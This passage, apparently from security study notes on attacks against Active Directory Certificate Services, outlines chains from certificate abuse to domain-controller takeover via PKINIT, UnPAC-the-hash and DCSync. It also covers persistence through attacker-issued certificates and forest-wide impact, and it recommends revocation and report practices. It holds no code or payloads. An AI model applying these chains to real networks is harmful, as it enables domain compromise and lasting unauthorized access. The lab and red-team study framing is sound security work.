| [TryHackMe — Attacktive Directory](https://tryhackme.com/room/attacktivedirectory) | Basic AD chain (for checking the steps before ADCS) | THM official description |

AD CS changes **do not invalidate already-issued certificates even if rolled back**, so in labs too,
record the `requestID` and issuer of each issuance. In actual red team engagements, **always include
all issuance request IDs and CRL/revocation recommendations in the report**.

---

## 9. Attacks leading to the next step

- **All the way to DC takeover**: ESC8 (or a machine template from ESC1/ESC4) → PKINIT →
  UnPAC-the-hash → machine account NT hash → `secretsdump` DCSync. For details on the poisoning/coercion
  side, see [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]].
- **Re-entering the Kerberos chain**: After impersonating a user with Shadow Credentials,
  re-entering through the S4U2Self/S4U2Proxy step of the [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|Kerberos delegation chain]]
  creates a three-stage linkage of **certificate → ticket → delegation**.
- **Persistence**: A valid certificate issued by the attacker remains until the CA rolls over. In particular,
  **machine account certificates** are not erased by a password reset, so detection and response require
  **certificate revocation (CRL) and NTAuth store cleanup**. For deeper attacker persistence techniques,
  see the AdminSDHolder section of [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics]].
- **Forest boundary**: If there is a cross-domain Enterprise CA within the same Forest, the impact of ESC1–15
  spreads across the entire Forest. The principle that **the security boundary is the Forest** is maintained as-is in PKI too.

---

- Source list: [SpecterOps — Certified Pre-Owned (whitepaper)](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), [ly4k/Certipy](https://github.com/ly4k/Certipy), [HackTricks — AD CS](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/ad-certificates), [Microsoft — KB5014754](https://support.microsoft.com/kb/5014754), [dirkjanm — Shadow Credentials / PKINIT](https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/), [TrustedSec — EKUwu(ESC15)](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc), [Oliver Lyak — ESC9/ESC10 deep dive](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7), [Microsoft — EDITF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/dc65a4ee-8ac7-4bc5-a7ec-db9eef3a0a21), [Orange Cyberdefense GOAD](https://github.com/Orange-Cyberdefense/GOAD)